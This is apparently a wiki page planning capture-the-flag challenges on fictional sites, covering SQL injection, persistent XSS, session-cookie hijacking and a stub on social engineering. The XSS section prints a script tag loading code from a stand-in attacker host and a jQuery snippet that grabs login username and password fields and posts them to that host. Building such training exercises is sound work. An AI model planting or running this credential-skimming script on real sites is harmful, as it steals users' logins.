Welcome to the phonypictures-ctf wiki!

## SQL Injection
Amazone.com website. Need to extract username and password for the IT guy. Very simple SQL database with `products` and `users` tables. The search field doesn't sanitise its inputs when it runs a:

```
SELECT * FROM products WHERE name LIKE "blah";
```

## XSS (Persistent)
Company intranet has a forum page. Posting new items to the page does not strip html / js tags. Can insert:

```
<script type="text/javascript" src="http://myexploit.com/exploit.js"></script>
```

or some arbitrary script which uses jquery to access the username/password fields of the login 

```
// something like:
$("#submit").click(function() {
   data = {
      username: $("#username").value,
      password: $("#password").value
   };
   $.post("http://myexploit.com/credentials", data, function(posted_data , status){
        alert("Just posted this data: " + posted_data);
   });
});
```

## Packet Sniffing & Session HiJacking
Watch passing traffic (on something like wireshark). Find a session cookie for FaceBlerg.com. Use a proxy (like burp proxy) or POSTMan (Chrome) to inject this cookie into our session. 

## Social Engineering
* Emails?

